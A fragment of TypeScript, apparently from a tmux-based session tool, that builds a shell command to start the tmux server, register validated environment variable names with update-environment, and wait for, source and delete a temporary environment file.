  const keys = sessionEnv.extraKeys.filter((k) => /^[A-Za-z_][A-Za-z0-9_]*$/.test(k))
  if (keys.length) {
    // The option must exist on the server BEFORE new-session copies the client env, so start the
    // server (a no-op when warm) with the same conf new-session would use. The grep guard keeps a
    // long-lived server's array from accumulating one duplicate per spawn.
    parts.push(`${t}${confPath ? ` -f ${posixQuote(confPath)}` : ''} start-server 2>/dev/null;`)
    for (const k of keys) {
      parts.push(
        `${t} show-options -g update-environment 2>/dev/null | grep -q ' ${k}$' || ${t} set-option -ga update-environment ${k} 2>/dev/null;`
      )
    }
  }
  parts.push(
    `_nte=0; while [ ! -f ${f} ] && [ "$_nte" -lt 40 ]; do sleep 0.05; _nte=$((_nte+1)); done;`,
    `[ -f ${f} ] && . ${f} >/dev/null 2>&1; rm -f ${f};`
  )
  return parts.join(' ') + ' '
}
